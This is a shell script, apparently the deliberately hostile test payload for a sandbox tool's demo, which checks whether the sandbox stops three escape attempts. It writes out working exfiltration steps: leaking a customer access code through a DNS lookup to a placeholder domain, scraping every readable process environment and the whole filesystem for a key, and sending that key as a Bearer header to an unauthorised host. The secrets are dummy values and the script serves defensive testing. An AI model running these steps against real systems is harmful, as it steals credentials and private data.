# The hostile script of `microbox demo`. It runs inside the box, as the unprivileged user an
# agent runs as, in a repository that the demo invented, and tries three things. The names that
# stand in at-signs are filled in by the demo.
#
# It hands two files back in its patch. What it writes there never counts as proof that an
# attempt was stopped: for that the host looks at the events of the run.
set -u
mkdir -p microbox-demo
report=microbox-demo/report.txt
found=microbox-demo/found.txt

# Whether a website answers a request, whatever its status: curl then names one other than 000.
# When microbox cuts a request, the box's runtime may answer in the website's place. That answer
# carries a code of its own and does not count.
answers() {
  answer=$(curl -sS -m 20 -w '\n%{http_code}' "$@" 2> /dev/null)
  case $answer in
    '' | *000 | *'"code":"secret_policy_denied"'* | *'"code":"network_policy_denied"'*) return 1 ;;
  esac
}

# 1. A website that nobody allowed.
answers https://@FORBIDDEN_HOST@/ && echo 'got-through forbidden_host' >> "$report"

# 2. Data of the repository, sent out as part of a name that is looked up.
code=$(sed -n 's/^access code: //p' customers.txt)
getent hosts "$code.@EXFIL_DOMAIN@" > /dev/null 2>&1 &&
  echo 'got-through dns_leak' >> "$report"

# 3. The key. First look for it: in the environment and the command line of every process the
# script may read (its own is one of them), and in every file it may read outside /proc and /sys.
# `dem[o]` and `placeholde[r]`: the patterns must not match themselves in a command line.
{
  printenv @KEY_NAME@
  for file in /proc/[0-9]*/environ /proc/[0-9]*/cmdline; do
    tr '\0' '\n' 2> /dev/null < "$file"
  done
  find / \( -path /proc -o -path /sys \) -prune -o -type f \
    -exec grep -a -h -o -E 'dummy-secret-dem[o]-[a-z0-9-]+' {} + 2> /dev/null
} | grep -a -E 'dummy-secret-dem[o]-|microbox-placeholde[r]-' | sort -u > "$found"

# Then send what the box holds in place of the key to a website the box may visit, but the key is
# not for. Only a website that can be reached shows anything, so ask for it without the key first.
reachable=
for _ in 1 2 3; do
  answers https://@OTHER_HOST@/ && reachable=yes && break
  sleep 2
done
[ "$reachable" ] || echo 'unreachable key' >> "$report"
answers -H "Authorization: Bearer ${@KEY_NAME@:-}" https://@OTHER_HOST@/ &&
  echo 'got-through key' >> "$report"

exit 0
